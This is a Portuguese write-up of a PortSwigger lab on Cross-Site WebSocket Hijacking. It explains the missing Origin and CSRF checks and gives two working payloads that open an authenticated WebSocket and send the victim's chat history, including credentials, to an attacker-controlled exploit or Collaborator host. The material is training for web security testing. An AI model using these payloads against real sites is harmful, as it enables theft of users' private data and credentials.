# Lab 03 — Cross-Site WebSocket Hijacking (CSWSH)

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/websockets/cross-site-websocket-hijacking/lab
**Categoria:** WebSockets

## Objetivo

Sequestrar conexão WebSocket autenticada para exfiltrar histórico de chat contendo credenciais da vítima.

## Vulnerabilidade

Cross-Site WebSocket Hijacking (CSWSH) é o equivalente do CSRF para WebSockets. O handshake:
- Usa apenas cookie de sessão para autenticação
- **Não possui token CSRF** no header ou mensagem de handshake
- Não valida o header `Origin`

Isso permite que uma página maliciosa abra uma conexão WebSocket no contexto da sessão da vítima.

**Verificação de vulnerabilidade (Burp Repeater):**
```http
# Modificar Origin no handshake:
GET /chat HTTP/1.1
Host: SEU-LAB-ID.web-security-academy.net
Upgrade: websocket
Connection: Upgrade
Origin: https://site-qualquer.com
Sec-WebSocket-Key: ...

# Se aceitar → vulnerável a CSWSH
HTTP/1.1 101 Switching Protocols
```

**Nota:** `Sec-WebSocket-Key` não protege contra CSWSH — é apenas para cache/proxy prevention, não é mecanismo de autenticação.

## Passos para resolver

1. Abrir o chat e analisar o handshake WebSocket no Burp — confirmar ausência de token CSRF
2. Verificar que o servidor não valida o header `Origin` (testar com Origin diferente no Repeater)
3. Hospedar exploit no exploit server
4. Entregar à vítima autenticada
5. Verificar log do exploit server — histórico do chat com credenciais em texto plano
6. Usar as credenciais para autenticar e completar o lab

## Exploit / Payload

```html
<html>
  <body>
    <script>
      /*
       * Esta página maliciosa estabelece conexão WebSocket
       * usando os cookies de sessão da vítima (incluídos automaticamente).
       * O servidor aceita pois não verifica a Origem nem tem token CSRF.
       */
      var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');

      ws.onopen = function() {
        // Solicitar histórico do chat ao servidor
        ws.send("READY");
      };

      ws.onmessage = function(event) {
        // Cada mensagem recebida (incluindo histórico) é exfiltrada
        fetch('https://SEU-EXPLOIT-SERVER.exploit-server.net/log', {
          method: 'POST',
          mode: 'no-cors',
          body: event.data
        });
      };
    </script>
  </body>
</html>
```

**Versão com Burp Collaborator:**

```javascript
var ws = new WebSocket('wss://SEU-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() { ws.send("READY"); };
ws.onmessage = function(event) {
  fetch('https://SEU-COLABORADOR.oastify.com', {
    method: 'POST',
    mode: 'no-cors',
    body: event.data
  });
};
```

## Por que funciona

Diferente de requisições HTTP, o protocolo WebSocket não implementa restrições de Same-Origin Policy automáticas — o navegador inclui cookies de sessão no handshake independente da origem da página que iniciou a conexão. Sem validação do header `Origin` pelo servidor e sem token CSRF no handshake, qualquer página maliciosa pode abrir uma conexão WebSocket autenticada usando os cookies da vítima. O servidor aceita a conexão pois o cookie de sessão é válido. Ao enviar "READY", o servidor retorna o histórico do chat — que neste lab contém credenciais em texto plano. Cada mensagem recebida é exfiltrada via `fetch` para o log do atacante com `mode: 'no-cors'` (sem necessidade de CORS, pois não precisa ler a resposta do log).
